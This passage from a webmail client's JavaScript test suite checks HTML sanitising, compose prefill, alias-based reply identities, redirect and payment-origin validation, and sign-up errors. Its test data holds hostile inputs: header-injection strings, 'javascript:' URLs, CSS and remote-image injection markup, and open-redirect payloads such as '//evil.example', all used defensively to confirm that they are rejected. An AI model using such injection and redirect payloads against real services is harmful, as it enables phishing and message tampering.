    `<p style="position:fixed;top:0;z-index:9;background:#fff;background-image:url(/x);color:image-set('/y' 1x);margin-top:-400px;font-family:'Evil';width:9999px;color:red!important;border-color:var(--x)">b</p>`);
  for (const s of ["color: #c00", "background-color: rgb(1,2,3)", "font-weight: bold", "text-align: center", "padding: 4px 8px", "border: 1px solid #ccc", "margin: 0 0 8px"]) {
    assert.ok(out.includes(s), `${s} missing: ${out}`);
  }
  assert.ok(out.includes("<p>b</p>"), out);
});

await check("quote: images only from data: or blob:, never a proxy link; the signature slot only on request", () => {
  const out = quote(`<img src="https://evil.test/a.png"><img src="cid:x"><img data-remote="1" style="display:inline-block"><img src="data:image/png;base64,iVBORw0KGgo="><img src="/api/proxy/image?u=a&amp;uid=1&amp;e=1&amp;s=x" srcset="https://evil.test/b.png 2x"><div class="mc-sig">s</div>`);
  assert.equal((out.match(/<img/g) ?? []).length, 1, out);
  assert.ok(!/evil|cid:|data-remote|class=|proxy/.test(out), out);
  const draft = sanitizeQuoteHtml(`<p><br></p><div class="mc-sig">s</div><p class="mc-sig x">a</p>`, { sigSlot: true }, purify);
  assert.ok(draft.includes('<div class="mc-sig">s</div>') && draft.includes("<p>a</p>"), draft);
});

await check("quote: hostile HTML stays out of the app document too", () => {
  for (const [, html, bad] of hostile) {
    const out = quote(html);
    assert.ok(!bad.test(out), out);
  }
});

await check("quote: a quoted newsletter reads plainly", () => {
  const out = quote(clean(newsletter).html);
  assert.ok(!/<style|class=|font-size|@media|data-remote|cdn\.news/.test(out), out);
  assert.ok(!/<table[^>]*width=/.test(out), `fixed table width kept: ${out}`);
  for (const s of ["Herbst-Sale", "<strong>50 %</strong>", 'href="https://shop.news.test/sale?id=9"', "padding: 40px 20px", "text-align: center"]) {
    assert.ok(out.includes(s), `${s} missing: ${out}`);
  }
});

// ── attachtype.ts ──────────────────────────────────────────────────────────

await check("attachments: blob: URLs never carry an active sender type", () => {
  for (const t of ["image/png", "image/jpeg", "image/gif", "image/webp", "application/pdf"]) assert.equal(blobType(t), t);
  assert.equal(blobType("Image/PNG; name=a.png"), "image/png");
  for (const t of ["text/html", "image/svg+xml", "application/xhtml+xml", "text/xml", "application/javascript", "text/plain", "multipart/related", "", "image/png2"]) {
    assert.equal(blobType(t), "application/octet-stream", t);
  }
});

// The inner part of an end-to-end message (docs/E2EE.md, stage C).
await check("mime: protected headers (inner part of an encrypted message)", async () => {
  const raw = buildMime({ ...message, bcc: undefined, protectedHeaders: true });
  const [head] = raw.split("\r\n\r\n", 1);
  assert.match(head, /Content-Type: multipart\/mixed;[^]*protected-headers="v1"/, "root type carries protected-headers");
  for (const l of head.split("\r\n")) assert.ok(l.length <= 78, `header line too long: ${l}`);
  const e = await PostalMime.parse(new TextEncoder().encode(raw), { attachmentEncoding: "arraybuffer" });
  assert.equal(e.subject, message.subject);
  assert.equal(e.attachments.length, 3);
  assert.ok(!/^Bcc:/im.test(head), "no Bcc in the inner part");
});

// ── prefill.ts: /mail/inbox?compose=1&to=…&cc=…&subject=… ──────────────────

await check("prefill: plain addresses, deduplicated and bounded", () => {
  const p = parsePrefill(new URLSearchParams("compose=1&to=anna%40example.test,%20mailto:Bob%40Example.test&to=anna%40example.test&cc=carl%40x.test;bob%40example.test&subject=Hallo%20Welt"));
  assert.deepEqual(p.to.map(a => a.email), ["anna@example.test", "Bob@Example.test"]);
  assert.deepEqual(p.cc.map(a => a.email), ["carl@x.test"], "an address already in To is not repeated in Cc");
  assert.equal(p.subject, "Hallo Welt");
  const many = new URLSearchParams();
  for (let i = 0; i < 40; i++) many.append("to", `u${i}@example.test`);
  assert.equal(parsePrefill(many).to.length, 20);
});

await check("prefill: hostile values are dropped", () => {
  const bad = [
    "Eve <eve@example.test>", "eve@example.test\r\nBcc: x@y.test", "javascript:alert(1)", "a@b", "@example.test", "eve@exa mple.test",
    "eve@example.test>", "\"q\"@example.test", "a:b@example.test", "x".repeat(250) + "@example.test",
  ];
  for (const v of bad) {
    const p = parsePrefill(new URLSearchParams({ to: v }));
    assert.equal(p.to.length, 0, `accepted ${JSON.stringify(v)}: ${JSON.stringify(p.to)}`);
  }
  const s = parsePrefill(new URLSearchParams({ subject: "Line one\r\nBcc: x@y.test\u2028" + "z".repeat(600) }));
  assert.ok(!/[\r\n\u2028]/.test(s.subject) && s.subject.length === 500, s.subject.slice(0, 40));
});

await check("prefill: composeHref round-trips", () => {
  const href = composeHref({ to: "anna@example.test", subject: "Grüße & mehr" });
  assert.ok(href.startsWith("/mail/inbox?compose=1&"), href);
  const p = parsePrefill(new URL(href, "https://mail.test").searchParams);
  assert.deepEqual(p.to.map(a => a.email), ["anna@example.test"]);
  assert.equal(p.subject, "Grüße & mehr");
});

// ── eai.ts: international addresses (RFC 6531) ──────────────────────────────

await check("eai: a non-ASCII local part cannot be sent to yet, an IDN domain can", () => {
  for (const e of ["jörg@bücher.example", "用户@例子.广告", "ñandú@example.test", "a b@example.test"]) {
    assert.ok(isInternational(e), e);
  }
  for (const e of ["anna@bücher.example", "anna@example.test", "Anna+tag@xn--bcher-kva.example", "no-at-sign-ü", "@ü.example", ""]) {
    assert.ok(!isInternational(e), e);
  }
  // A reply to such a sender: the address is valid syntax (the chip is
  // marked, not dropped) and compose names it before anything is sent.
  const replyAll = [{ email: "anna@bücher.example" }, { name: "Jörg", email: "jörg@bücher.example" }, { email: "用户@例子.广告" }];
  assert.equal(firstInternational(replyAll)?.email, "jörg@bücher.example");
  assert.equal(firstInternational([{ email: "anna@bücher.example" }]), undefined);
  assert.deepEqual(parsePrefill(new URLSearchParams("to=j%C3%B6rg%40b%C3%BCcher.example")).to.map(a => a.email), ["jörg@bücher.example"]);
});

// ── later.ts: snooze and scheduled-send times ──────────────────────────────

await check("later: snooze presets", () => {
  const tue = new Date(2026, 10, 24, 9, 30); // Tuesday morning
  const ids = laterPresets("snooze", tue).map(p => p.id);
  assert.deepEqual(ids, ["laterToday", "tomorrow", "weekend", "nextWeek"]);
  const at = Object.fromEntries(laterPresets("snooze", tue).map(p => [p.id, p.at]));
  assert.equal(at.laterToday.getHours(), 12);
  assert.equal(at.tomorrow.getDate(), 25);
  assert.equal(at.tomorrow.getHours(), 8);
  assert.equal(at.weekend.getDay(), 6);
  assert.equal(at.nextWeek.getDay(), 1);
  assert.equal(at.nextWeek.getDate(), 30);
  // Late on a Saturday: no "later today", no "this weekend".
  const sat = new Date(2026, 10, 28, 21, 0);
  assert.deepEqual(laterPresets("snooze", sat).map(p => p.id), ["tomorrow", "nextWeek"]);
  for (const p of laterPresets("snooze", sat)) assert.ok(p.at > sat);
});

await check("later: scheduled-send presets and the custom field", () => {
  const sun = new Date(2026, 10, 29, 18, 0);
  assert.deepEqual(laterPresets("send", sun).map(p => p.id), ["tomorrow", "tomorrowAfternoon"], "Monday is tomorrow already");
  const v = toLocalInput(new Date(2026, 0, 5, 7, 4));
  assert.equal(v, "2026-01-05T07:04");
  assert.equal(fromLocalInput(v).getTime(), new Date(2026, 0, 5, 7, 4).getTime());
  assert.equal(fromLocalInput("2026-02-31T10:00"), null);
  assert.equal(fromLocalInput("tomorrow"), null);
  const now = new Date(2026, 0, 5, 12, 0);
  assert.equal(laterProblem(new Date(2026, 0, 5, 11, 0), now), "past");
  assert.equal(laterProblem(new Date(2027, 1, 5, 11, 0), now), "tooFar");
  assert.equal(laterProblem(null, now), "invalid");
  assert.equal(laterProblem(new Date(2026, 0, 6, 8, 0), now), null);
});

// ── fromIdentity.ts: the From of a reply (hide-my-email aliases) ────────────

await check("reply from: the identity the message reached, never the account address for an alias", () => {
  const ids = [{ email: "anna@uplance.test" }, { email: "quiet.river.4821@uplance.test", hidden: true }, { email: "Info@Uplance.test" }];
  const pick = hints => pickIdentity(ids, hints)?.email;
  // Mail to the alias: from the alias (To, then Cc; case and +tag ignored).
  assert.equal(pick(["shop@ext.test", "Quiet.River.4821@uplance.test"]), "quiet.river.4821@uplance.test");
  assert.equal(pick(["shop@ext.test", "bob@ext.test", "quiet.river.4821+orders@UPLANCE.test"]), "quiet.river.4821@uplance.test");
  // Order of evidence: the first hint that is an identity wins, except that
  // an alias named anywhere wins over the account's addresses.
  assert.equal(pick(["shop@ext.test", "quiet.river.4821@uplance.test", "anna@uplance.test"]), "quiet.river.4821@uplance.test");
  assert.equal(pick(["shop@ext.test", "info@uplance.test", "anna@uplance.test"]), "Info@Uplance.test");
  assert.equal(pick(["shop@ext.test", "info@uplance.test", "quiet.river.4821@uplance.test"]), "quiet.river.4821@uplance.test");
  // The user's own message sent from the alias: from the alias again.
  assert.equal(pick(["quiet.river.4821@uplance.test", "bob@ext.test"]), "quiet.river.4821@uplance.test");
  // No identity among them, or no hints: the default (undefined here).
  assert.equal(pick(["shop@ext.test"]), undefined);
  assert.equal(pick(undefined), undefined);
  assert.equal(baseAddress(" A.B+x@Ex.TEST "), "a.b@ex.test");
  assert.equal(baseAddress("+x@ex.test"), "+x@ex.test");
  // Reply all: the alias is the From, not a recipient.
  assert.deepEqual(withoutAddress([{ email: "shop@ext.test" }, { email: "Quiet.River.4821+a@uplance.test" }], "quiet.river.4821@uplance.test"), [{ email: "shop@ext.test" }]);
});

await check("reply from: the delivered-to address decides, not the sender's To and Cc", () => {
  const ids = [{ email: "anna@uplance.test" }, { email: "quiet.river.4821@uplance.test", hidden: true }, { email: "info@uplance.test" }, { email: "calm.lake.17@uplance.test", hidden: true }];
  // The re-audit: RCPT TO the alias, headers name guessed account addresses
  // (and From the account address itself).
  const hostile = { deliveredTo: "quiet.river.4821@uplance.test", headers: ["anna@uplance.test", "alice@uplance.test", "anna@uplance.test", "info@uplance.test", "bob2@uplance.test"] };
  assert.equal(pickIdentity(ids, hostile)?.email, "quiet.river.4821@uplance.test");
  // Tag and case in the record do not matter; another alias in the headers neither.
  assert.equal(pickIdentity(ids, { deliveredTo: "Quiet.River.4821+Shop@UPLANCE.test", headers: ["calm.lake.17@uplance.test"] })?.email, "quiet.river.4821@uplance.test");
  // Delivered to the account address: from it, even with an alias in To.
  assert.equal(pickIdentity(ids, { deliveredTo: "anna@uplance.test", headers: ["quiet.river.4821@uplance.test"] })?.email, "anna@uplance.test");
  // Delivered to an address that is no identity (catch-all): the default,
  // never a guess from the headers.
  assert.equal(pickIdentity(ids, { deliveredTo: "random@uplance.test", headers: ["anna@uplance.test", "info@uplance.test"] }), undefined);

  // Older mail (no record): headers, but any alias in To or Cc beats the
  // account address wherever it stands.
  assert.equal(pickIdentity(ids, { headers: ["mallory@ext.test", "anna@uplance.test", "bob@ext.test", "quiet.river.4821+x@uplance.test"] })?.email, "quiet.river.4821@uplance.test");
  assert.equal(pickIdentity(ids, { headers: ["mallory@ext.test", "info@uplance.test", "anna@uplance.test"] })?.email, "info@uplance.test");
  assert.equal(pickIdentity(ids, { headers: [] }), undefined);

  // The compose warning: reached an alias, From is not an alias.
  assert.equal(reachedAlias(ids, hostile)?.email, "quiet.river.4821@uplance.test");
  assert.equal(revealsAlias(ids, hostile, "quiet.river.4821@uplance.test"), false);
  assert.equal(revealsAlias(ids, hostile, "Anna@Uplance.test"), true);
  assert.equal(revealsAlias(ids, hostile, "info@uplance.test"), true);
  assert.equal(revealsAlias(ids, hostile, "calm.lake.17@uplance.test"), false); // another alias: no account address
  assert.equal(revealsAlias(ids, hostile, ""), false); // From not chosen yet
  assert.equal(revealsAlias(ids, { deliveredTo: "anna@uplance.test", headers: ["quiet.river.4821@uplance.test"] }, "anna@uplance.test"), false);
  assert.equal(revealsAlias(ids, { headers: ["mallory@ext.test", "quiet.river.4821@uplance.test"] }, "anna@uplance.test"), true);
  assert.equal(revealsAlias(ids, { headers: ["mallory@ext.test", "info@uplance.test"] }, "anna@uplance.test"), false);
  assert.equal(revealsAlias(ids, undefined, "anna@uplance.test"), false); // new mail
});

await check("reply from: an alias that is disabled or deleted never falls back to the account address", () => {
  const main = { email: "anna@uplance.test" };
  const other = { email: "calm.lake.17@uplance.test", hidden: true };
  // quiet.river.4821 was the alias the mail reached; it is no identity any more.
  const off = { deliveredTo: "quiet.river.4821@uplance.test", deliveredToAlias: true, aliasState: "disabled", headers: ["anna@uplance.test"] };
  const gone = { ...off, aliasState: "deleted" };
  for (const h of [off, gone]) {
    // No From at all, the user chooses: not anna@, not info@, and not
    // another alias either (it would tie the two aliases together for that
    // correspondent; verification audit v3, N5).
    assert.equal(pickIdentity([main, { email: "info@uplance.test" }], h), undefined);
    assert.equal(defaultFrom([main, { email: "info@uplance.test" }], h), "");
    assert.equal(pickIdentity([main, other], h), undefined);
    assert.equal(defaultFrom([main, other], h), "");
    // The lost-alias warning speaks instead of revealsAlias.
    assert.equal(reachedAlias([main, other], h), undefined);
    assert.equal(revealsAlias([main], h, "anna@uplance.test"), false);
  }
  assert.equal(lostAlias([main], off), "disabled");
  assert.equal(lostAlias([main], gone), "deleted");
  assert.equal(lostAlias([main], { ...off, deliveredTo: "Quiet.River.4821+Shop@uplance.test" }), "disabled");
  // Turned on again: an identity once more, nothing is lost.
  const back = [main, { email: "quiet.river.4821@uplance.test", hidden: true }];
  assert.equal(lostAlias(back, off), undefined);
  assert.equal(defaultFrom(back, off), "quiet.river.4821@uplance.test");
  // Not an alias (catch-all, account address): the default as before.
  const plain = { deliveredTo: "random@uplance.test", headers: [] };
  assert.equal(lostAlias([main], plain), undefined);
  assert.equal(pickIdentity([main], plain), undefined);
  assert.equal(defaultFrom([main], plain), "anna@uplance.test");
  assert.equal(defaultFrom([main], undefined), "anna@uplance.test");
  assert.equal(defaultFrom([], undefined), "");
});

await check("reply from: own Sent mail from an alias that is disabled or deleted (no deliveredTo)", () => {
  const main = { email: "anna@uplance.test" };
  const other = { email: "calm.lake.17@uplance.test", hidden: true };
  // The user wrote to bob@ from quiet.river.4821, then turned it off.
  const off = { sentAlias: "quiet.river.4821@uplance.test", aliasState: "disabled", headers: ["quiet.river.4821@uplance.test", "bob@ext.test"] };
  const gone = { ...off, aliasState: "deleted" };
  for (const h of [off, gone]) {
    assert.equal(pickIdentity([main, other], h), undefined);
    assert.equal(defaultFrom([main, other], h), "");
    assert.equal(defaultFrom([main], h), "");
  }
  assert.equal(lostAlias([main, other], off), "disabled");
  assert.equal(lostAlias([main, other], gone), "deleted");
  // Still an identity: the follow-up goes out from it, nothing is lost.
  const live = [main, other, { email: "quiet.river.4821@uplance.test", hidden: true }];
  const on = { ...off, aliasState: "active" };
  assert.equal(lostAlias(live, on), undefined);
  assert.equal(defaultFrom(live, on), "quiet.river.4821@uplance.test");
  assert.equal(reachedAlias(live, on)?.email, "quiet.river.4821@uplance.test");
  assert.equal(revealsAlias(live, on, "anna@uplance.test"), true);
  // Turned on again while composing: reachedAlias finds it (Compose then
  // switches the From it started with).
  assert.equal(reachedAlias(live, off)?.email, "quiet.river.4821@uplance.test");
  // Own Sent mail from the account address: the default as before.
  assert.equal(defaultFrom([main, other], { headers: ["anna@uplance.test", "bob@ext.test"] }), "anna@uplance.test");
});

await check("reply from: own Sent mail whose From is no identity any more (fromAliasState gone)", () => {
  const main = { email: "anna@uplance.test" };
  const other = { email: "calm.lake.17@uplance.test", hidden: true };
  // The alias was deleted: the server only says the From is no current
  // identity ("gone"), never "deleted". The headers name the account
  // address (To of a reply all), which must not be picked.
  const gone = { sentAlias: "quiet.river.4821@uplance.test", aliasState: "gone", headers: ["quiet.river.4821@uplance.test", "anna@uplance.test", "bob@ext.test"] };
  assert.equal(pickIdentity([main, other], gone), undefined);
  assert.equal(defaultFrom([main, other], gone), "");
  assert.equal(defaultFrom([main], gone), "");
  // The lost-alias warning, without a "turn it on again" link.
  assert.equal(lostAlias([main, other], gone), "deleted");
  assert.equal(revealsAlias([main, other], gone, "anna@uplance.test"), false);
  // A flagged message without any From: still no sender preselected.
  const blank = { sentAlias: "", aliasState: "gone", headers: ["anna@uplance.test"] };
  assert.equal(pickIdentity([main], blank), undefined);
  assert.equal(defaultFrom([main], blank), "");
  assert.equal(lostAlias([main], blank), "deleted");
});

// The sign-in page's ?next= (re-audit): only a page of this origin, else
// the mail app. These used to crash the route (history.replaceState with
// another origin throws), and on every reload.
await check("nextPath: ?next= stays on this origin", () => {
  const origin = "https://mail.example.org";
  const at = q => nextPath(q, origin);
  for (const bad of ["?next=/%5Cevil.example/", "?next=/%09/evil.example/", "?next=/%0A/evil.example", "?next=/%5C%5Cevil.example",
    "?next=//evil.example", "?next=https://evil.example/x", "?next=/.//evil.example", "?next=mail", "?next=", ""]) {
    assert.equal(at(bad), HOME_PATH, bad);
  }
  assert.equal(at("?next=/settings/security"), "/settings/security");
  assert.equal(at("?next=" + encodeURIComponent("/mail/inbox?q=a b#x")), "/mail/inbox?q=a%20b#x");
  assert.equal(at("?next=/mail/../settings"), "/settings");
});

// The password policy answers exactly like the server's: the case table is
// read from internal/auth/passwordpolicy_test.go, so the two cannot drift.
await check("pay origin: https only; http only on a loopback host while the app runs on http", () => {
  assert.equal(payOriginOf("https://pay.uplance.email/checkout?lang=de#t=x", "https:"), "https://pay.uplance.email");
  assert.equal(payOriginOf("https://pay.uplance.email/checkout", "http:"), "https://pay.uplance.email");
  // a deployed app (https) never goes to an http payment page, not even on localhost
  assert.equal(payOriginOf("http://pay.uplance.email/checkout", "https:"), "");
  assert.equal(payOriginOf("http://localhost:8025/checkout", "https:"), "");
  assert.equal(payOriginOf("http://pay.localhost:8025/checkout", "https:"), "");
  // local development (docs/BILLING.md): the app on http, the payment pages on a loopback host
  assert.equal(payOriginOf("http://pay.localhost:8025/checkout?lang=de#t=x", "http:"), "http://pay.localhost:8025");
  assert.equal(payOriginOf("http://localhost:8025/checkout", "http:"), "http://localhost:8025");
  assert.equal(payOriginOf("http://127.0.0.1:8025/checkout", "http:"), "http://127.0.0.1:8025");
  assert.equal(payOriginOf("http://[::1]:8025/checkout", "http:"), "http://[::1]:8025");
  // only loopback names, even in development
  for (const u of ["http://pay.uplance.email/checkout", "http://localhost.evil.example/x", "http://evil-localhost/x", "http://127.0.0.2/x"]) {
    assert.equal(payOriginOf(u, "http:"), "", u);
  }
  for (const u of ["javascript:alert(1)", "data:text/html,x", "//pay.uplance.email/x", "not a url", ""]) {
    assert.equal(payOriginOf(u, "https:"), "", u);
    assert.equal(payOriginOf(u, "http:"), "", u);
  }
});

await check("legal links on the onion host: the clearnet site, never an .onion one; clearnet unchanged", () => {
  assert.equal(clearnetHref("/impressum", false, "https://uplance.email"), "/impressum");
  assert.equal(clearnetHref("/impressum", false, ""), "/impressum");
  assert.equal(clearnetHref("/impressum", true, "https://mail.example.org"), "https://mail.example.org/impressum");
  assert.equal(clearnetHref("/terms?lang=en", true, "https://mail.example.org/"), "https://mail.example.org/terms?lang=en");
  // not known yet, not https, or an onion name: the fallback
  assert.equal(clearnetHref("/datenschutz", true, ""), CLEARNET_FALLBACK + "/datenschutz");
  assert.equal(clearnetHref("/datenschutz", true, "http://mail.example.org"), CLEARNET_FALLBACK + "/datenschutz");
  assert.equal(clearnetHref("/kuendigen", true, "https://abcdef.onion"), CLEARNET_FALLBACK + "/kuendigen");
  assert.equal(clearnetHref("widerruf", true, undefined), CLEARNET_FALLBACK + "/widerruf");
  assert.equal(clearnetHost("https://mail.example.org/x"), "mail.example.org");
  assert.equal(clearnetHost(null), "uplance.email");
});

await check("legal anchors: a clause that appears after /api/legal answered is still scrolled to", async () => {
  const dom = new JSDOM(`<!doctype html><article id="card"><h1>Nutzungsbedingungen</h1></article>`);
  const doc = dom.window.document;
  const seen = [];
  dom.window.HTMLElement.prototype.scrollIntoView = function () { seen.push(this.id); };
  const card = doc.getElementById("card");
  // the text (with the anchor) comes later, as on a cold load of /nutzungsbedingungen#missbrauch
  const stop = scrollToWhenPresent("missbrauch", card, 1000);
  assert.deepEqual(seen, []);
  const h = doc.createElement("h2");
  h.id = "missbrauch";
  card.append(h);
  await new Promise(r => setTimeout(r, 20));
  assert.deepEqual(seen, ["missbrauch"]);
  stop();
  // already there (a same-page link): at once, nothing left to clean up
  scrollToWhenPresent("missbrauch", card, 1000)();
  assert.deepEqual(seen, ["missbrauch", "missbrauch"]);
  // never appears: no scroll, the watch ends
  scrollToWhenPresent("gibt-es-nicht", card, 1000)();
  assert.deepEqual(seen, ["missbrauch", "missbrauch"]);
  assert.equal(hashId("#kostenpflichtige-plaene"), "kostenpflichtige-plaene");
  assert.equal(hashId("#unterst%C3%BCtzung"), "unterstützung");
  assert.equal(hashId("#%E0%A4%A"), "");
  assert.equal(hashId(""), "");
});

await check("password policy: same answers as internal/auth", () => {
  const src = readFileSync(new URL("../../internal/auth/passwordpolicy_test.go", import.meta.url), "utf8");
  const table = src.slice(src.indexOf("var policyCases"), src.indexOf("func TestPasswordPolicy"));
  const cases = [...table.matchAll(/\{("(?:[^"\\]|\\.)*"), (nil|\[\]string\{[^}]*\}), "([a-z_]*)"\},/g)];
  assert.ok(cases.length >= 15, `only ${cases.length} cases parsed`);
  for (const [, pw, avoid, want] of cases) {
    const list = avoid === "nil" ? [] : [...avoid.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map(m => JSON.parse(`"${m[1]}"`));
    const got = checkPassword(JSON.parse(pw), list) ?? "";
    assert.equal(got, want, `${pw} with ${JSON.stringify(list)}`);
  }
});

// ── swPolicy.ts: the service worker only where push needs it (§ 25 TDDDG) ──

await check("service worker: never registered without push, removed when push is gone", () => {
  const none = { registered: false, subscribed: false };
  for (const m of ["load", "anonymous", "signout"]) assert.equal(swAction(m, none), "keep", m); // nothing is registered by tidying
  const stale = { registered: true, subscribed: false };
  for (const m of ["load", "anonymous", "signout"]) assert.equal(swAction(m, stale), "remove", m);
  const push = { registered: true, subscribed: true };
  assert.equal(swAction("load", push), "update"); // push keeps working, with the current sw.js
  assert.equal(swAction("anonymous", push), "keep");
  assert.equal(swAction("signout", push), "keep");
  const main = readFileSync(new URL("../src/main.tsx", import.meta.url), "utf8");
  assert.ok(!main.includes("serviceWorker.register("), "main.tsx registers the service worker for every visitor");
});

// ── legal/terms.ts mirrors internal/legal/terms/terms.go ─────────────────────

await check("terms: version, sections, TKG notice and minimum age match the server", () => {
  const go = readFileSync(new URL("../../internal/legal/terms/terms.go", import.meta.url), "utf8");
  assert.equal(go.match(/const Version = "([^"]+)"/)?.[1], TERMS_VERSION);
  for (const [name, id] of Object.entries({ Abuse: TERMS_SECTIONS.abuse, Suspension: TERMS_SECTIONS.suspension, Illegal: TERMS_SECTIONS.illegal, Redress: TERMS_SECTIONS.redress })) {
    assert.ok(new RegExp(`Section${name} += "${id}"`).test(go), `Section${name}`);
  }
  // The Go constant is two string literals joined with +.
  const joined = k => [...go.slice(go.indexOf(k)).matchAll(/"((?:[^"\\]|\\.)*)"/g)].slice(0, 2).map(m => m[1]).join("");
  assert.equal(joined("TKGNoticeDE ="), TKG_NOTICE.de);
  assert.equal(joined("TKGNoticeEN ="), TKG_NOTICE.en);
  assert.equal(Number(go.match(/const MinimumAge = (\d+)/)?.[1]), MINIMUM_AGE);
});

await check("terms: the one-time terms notice names the date of the current version", () => {
  // Found in QA of v1.14.0: the terms moved to 2026-12-12.1, but the notice
  // existing accounts see still announced the 2 December prices.
  const page = readFileSync(new URL("../src/features/legal/TermsPage.tsx", import.meta.url), "utf8");
  const common = readFileSync(new URL("../src/i18n/common.ts", import.meta.url), "utf8");
  const de = page.match(/Stand: ([^·]+?) ·/)?.[1];
  const en = page.match(/Last updated: ([^·]+?) ·/)?.[1];
  assert.ok(de && en, "TermsPage.tsx: no date in STAND");
  const notices = [...common.matchAll(/"termsNotice\.text": "([^"]*)"/g)].map(m => m[1]);
  assert.equal(notices.length, 2, "termsNotice.text in en and de");
  assert.ok(notices[0].includes(`(${en})`), `en notice does not name ${en}`);
  assert.ok(notices[1].includes(`(${de})`), `de notice does not name ${de}`);
});

// ── auth/SignupPage.tsx: starting Turnstile must not eat the first key ──────

await check("signup: the human check starts in the bubble phase (a capture-phase state change swallows the first character)", () => {
  // Found in QA: with a Turnstile site key the first character typed into
  // any sign-up field was lost. React renders a state change made in a
  // capture handler before the field's onChange runs, which puts the old
  // value back. jsdom does not run microtasks between listeners, so the
  // source is checked.
  const src = readFileSync(new URL("../src/features/auth/SignupPage.tsx", import.meta.url), "utf8");
  assert.ok(src.includes("onInput={startCaptcha}") && src.includes("onChange={startCaptcha}"), "startCaptcha not on onInput/onChange");
  assert.ok(!/on(Input|Change)Capture=\{startCaptcha\}/.test(src), "startCaptcha on a capture-phase handler");
});

await check("signup: a refused sign-up is never silent (uplance.email: 'sent back to the form')", () => {
  // Found after the move to uplance.email: a refused sign-up showed its
  // error at the top of the form, off screen while the user is at the
  // button, and a validation answer for a field the form does not show
  // showed nothing at all.
  // An ApiError (src/api/client.ts) without importing the client: its
  // BroadcastChannel would keep Node running.
  class ApiError extends Error {
    constructor(status, code, message, fields = {}) { super(message); this.status = status; this.code = code; this.fields = fields; }
  }
  const text = e => `T(${e.code ?? e.message})`;
  const v = fields => new ApiError(422, "validation_failed", "Some fields are invalid", fields);

  // A field the form does not show: a general message with the server's words.
  let f = signupFailure(v({ publicKey: "The key is not valid." }), text);
  assert.deepEqual(f.fields, {});
  assert.deepEqual(f.alert, { key: "signup.rejected", detail: "The key is not valid." });
  for (const name of ["kdf", "salt", "termsVersion", "captchaToken", "keys"]) {
    f = signupFailure(v({ [name]: "x" }), text);
    assert.equal(f.alert.key, "signup.rejected", name);
  }
  // Shown and hidden fields together: both.
  f = signupFailure(v({ password: "Too short.", salt: "Bad salt." }), text);
  assert.deepEqual(f.fields, { password: "Too short." });
  assert.deepEqual(f.alert, { key: "signup.rejected", detail: "Bad salt." });
  // No fields at all: still a message (the server's).
  f = signupFailure(v({}), text);
  assert.deepEqual(f.alert, { key: "signup.rejected", detail: "Some fields are invalid" });
  // Only shown fields: they go under the fields, the button says to look there.
  for (const name of FORM_FIELDS) {
    f = signupFailure(v({ [name]: "Wrong." }), text);
    assert.deepEqual(f.fields, { [name]: "Wrong." }, name);
    assert.deepEqual(f.alert, { key: "signup.checkFields" }, name);
  }
  // Taken: under the address, the live check flips, and a message at the button.
  f = signupFailure(new ApiError(409, "address_taken", "This address is already taken."), text);
  assert.deepEqual(f, { fields: { localPart: "This address is already taken." }, taken: true, alert: { key: "signup.checkFields" } });
  // Everything else (human check, rate limits, network, a crypto error in the browser): the error's text.
  assert.deepEqual(signupFailure(new ApiError(429, "rate_limited", "Too many"), text).alert, { key: "signup.rateLimited" });
  for (const code of ["captcha_failed", "captcha_required", "captcha_unavailable", "signup_disabled", "network", "http_502", "bad_json"]) {
    assert.deepEqual(signupFailure(new ApiError(400, code, "m"), text).alert, { text: `T(${code})` }, code);
  }
  assert.deepEqual(signupFailure(new TypeError("argon2 worker failed"), text).alert, { text: "T(argon2 worker failed)" });
  assert.deepEqual(signupFailure("odd", () => "generic").alert, { text: "generic" });

  // The page uses it, puts the message right above the button and refuses a second submit while busy.
  const src = readFileSync(new URL("../src/features/auth/SignupPage.tsx", import.meta.url), "utf8");
  assert.ok(src.includes("signupFailure(err, errorMessage)"), "SignupPage does not use signupFailure");
  assert.ok(/\{error && <div ref=\{errorRef\}[^\n]*\n\s*<Button type="submit"/.test(src), "the error is not right above the submit button");
  assert.ok(src.includes("if (busy) return;"), "no guard against a second submit");
  // Every key the page may show exists in both languages.
  const i18n = readFileSync(new URL("../src/features/auth/i18n.ts", import.meta.url), "utf8");
  for (const k of ["signup.failed", "signup.checkFields", "signup.rejected", "signup.rateLimited"]) {
    assert.equal(i18n.split(`"${k}":`).length - 1, 2, `${k} not in en and de`);
  }
});

if (failed) {
  console.log(`\n${failed} check(s) failed`);
  process.exit(1);
}
console.log("\nall mail checks passed");
